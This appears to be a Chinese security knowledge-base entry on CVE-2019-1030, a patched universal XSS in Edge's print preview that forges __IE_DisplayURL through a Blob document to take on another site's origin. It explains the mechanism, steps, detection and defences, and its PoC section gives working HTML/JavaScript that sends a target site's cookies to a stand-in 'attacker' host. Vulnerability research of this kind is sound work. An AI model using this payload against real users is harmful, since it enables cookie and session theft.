---
id: web-generic-xss-edge-print-preview-uxss-blob-displayurl
title: Edge 打印预览上下文 UXSS：onbeforeprint 注入 javascript 伪协议 iframe，Blob 伪造 __IE_DisplayURL 打印文档读取任意站点 Cookie（CVE-2019-1030）
type: scenario
domain: web
path: web/generic/xss
technique: edge-print-preview-displayurl-uxss
tags:
- xss
- uxss
- edge
- browser
- print-preview
- blob
- iframe
- cve-2019-1030
cve:
- CVE-2019-1030
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1269
  verified_at: '2026-12-14T20:15:37+08:00'
  notes: '已对照原文核对：打印预览把页面复制到临时 .htm 重渲染并注入 __IE_DisplayURL/BASE HREF、script 不执行但 onbeforeprint 注入的 javascript: iframe 在 file: 上下文执行、Blob 伪造带 __IE_DisplayURL=https://www.bing.com/ 的打印文档使来源变为目标站、内层 javascript: iframe 读 document.cookie 外带，均与原文及图01/02 一致；原文引用 MSRC CVE-2019-1030 公告，未写具体受影响 Edge 版本区间，affected_versions 已 clear；最终 PoC 未在 EdgeHTML 环境复跑。'
url: /docs/web/generic/xss/web-generic-xss-edge-print-preview-uxss-blob-displayurl/
draft: false
kb_aliases:
- Edge UXSS
- 打印预览 UXSS
- __IE_DisplayURL 伪造
- print preview uXSS
- CVE-2019-1030
---

## 一句话结论

Edge（EdgeHTML）的打印预览会把页面复制到临时文件重新渲染，并依据 `__IE_DisplayURL` 属性设定文档来源；攻击者在 `onbeforeprint` 中注入 `javascript:` iframe 使其在打印预览（`file:` 上下文）中执行，再用 Blob URL 构造带 `__IE_DisplayURL="https://目标站/"` 的伪造打印文档并令 top 跳转，打印预览即把该文档来源视为目标站，内层 `javascript:` iframe 以目标站身份读取 `document.cookie`，形成通用 XSS。

## 原理

- **打印预览实现**：`window.print()` 时 Edge 把页面序列化到临时 `.htm` 文件重新渲染（Process Monitor 可见 `MicrosoftEdgeCP` 在包临时目录创建/写入 .htm）；转换后 `<script>` 不执行、iframe 指向本地文件，HTML 元素被加上 `__IE_DisplayURL`（记录原始 URL）与 `<BASE HREF>`。
- **特殊属性**：打印预览通过 `__IE_DisplayURL` 获知文档来源；文档虽以 `file:` URI 打开，但其中发起的请求会模拟原始站点的行为。
- **javascript: iframe 存活**：`onbeforeprint` 在转换前触发，此时注入的 `<iframe src="javascript:...">` 不会被转换为本地文件；在打印预览上下文执行时 `top.location.protocol == 'file:'`，可确认已进入打印预览。
- **伪造打印文档**：在执行的 JS 中 `URL.createObjectURL(new Blob([伪造文档], {type:'text/html'}))` 生成 Blob URL，并把 `top.location` 指向它；伪造文档含 `__IE_DisplayURL="https://目标站/"`、`<BASE HREF>` 和内层 `javascript:` iframe。打印预览把 Blob 内容当作合法打印文档，按 `__IE_DisplayURL` 把文档来源设为目标站。
- **执行与窃取**：内层 `javascript:` iframe 以目标站身份执行，读取 `top.document.cookie` 并外带，完成 UXSS。
- **影响**：诱导受害者访问攻击页面并触发打印（按钮/自动 print），即可读取任意目标站点在该浏览器中的非 HttpOnly Cookie 与同源数据。

## 触发条件

- 受害者使用受影响的 Edge（EdgeHTML，CVE-2019-1030）；
- 攻击者页面可执行 JS 并调用 `window.print()` 或诱导用户点击打印；
- 目标站点 Cookie 非 HttpOnly（`document.cookie` 可读）。

## 利用步骤

1. 页面注册 `window.onbeforeprint`，在事件中向 DOM 注入 `<iframe src="javascript:if(top.location.protocol=='file:'){...}">`。
2. 调用 `window.print()`；Edge 生成打印预览，转换过程保留 `javascript:` iframe 并在打印预览上下文执行。
3. iframe 内用 `setTimeout` 把 `top.location` 跳到 `URL.createObjectURL(new Blob([伪造打印文档],{type:'text/html'}))`。
4. 伪造打印文档包含 `__IE_DisplayURL="https://目标站/"`、`<BASE HREF>` 与内层 `javascript:` iframe（读取 `document.cookie` 并外带）。
5. 打印预览按 `__IE_DisplayURL` 把来源设为目标站，内层脚本以目标站身份执行并外带 Cookie。

## PoC

```html
<textarea id="qd">
<HTML __IE_DisplayURL="https://www.bing.com/"><HEAD><BASE HREF="https://www.bing.com/"></HEAD>
<BODY><iframe src="javascript:qa=top.document.createElement('img');
qa.src='http://attacker/?'+escape(btoa(top.document.cookie));
top.document.body.appendChild(qa);"></iframe></BODY></HTML>
</textarea>
<script>
var qdiv = document.createElement('div');
document.body.appendChild(qdiv);
window.onbeforeprint = function () {
  qdiv.innerHTML = `<iframe src="javascript:if(top.location.protocol=='file:'){setTimeout(function(){top.location=URL.createObjectURL(new Blob([top.document.getElementById('qd').value],{type:'text/html'}))},1000)}"></iframe>`;
};
window.print();
</script>
```

## 变体与关联

- 变体：同类 `__IE_DisplayURL` 滥用的打印预览来源混淆；其他浏览器打印/预览/离线快照上下文的来源隔离缺陷。
- 关联：iframe `javascript:` scheme XSS [[web-generic-xss-markdown-iframe-javascript-scheme-newline]]、srcdoc 同源执行 [[web-generic-xss-srcdoc-html-entity-keyword-filter-bypass]]、移动端 WebView UXSS [[mobile-android-webview-jsb-auth-race-pending-entry-uxss]]。
- 边界：仅 EdgeHTML（CVE-2019-1030 已修复）；需用户触发打印；HttpOnly Cookie 不可读；伪造文档依赖打印预览对 `__IE_DisplayURL` 的信任。

## 检测与防御

- 检测：页面/流量中出现 `__IE_DisplayURL` 伪造打印文档特征、`onbeforeprint` 注入 `javascript:` iframe。
- 防御：及时更新 Edge；Cookie 设置 HttpOnly/SameSite；浏览器应在打印预览中严格隔离来源、禁止 `javascript:` 与伪造来源属性。
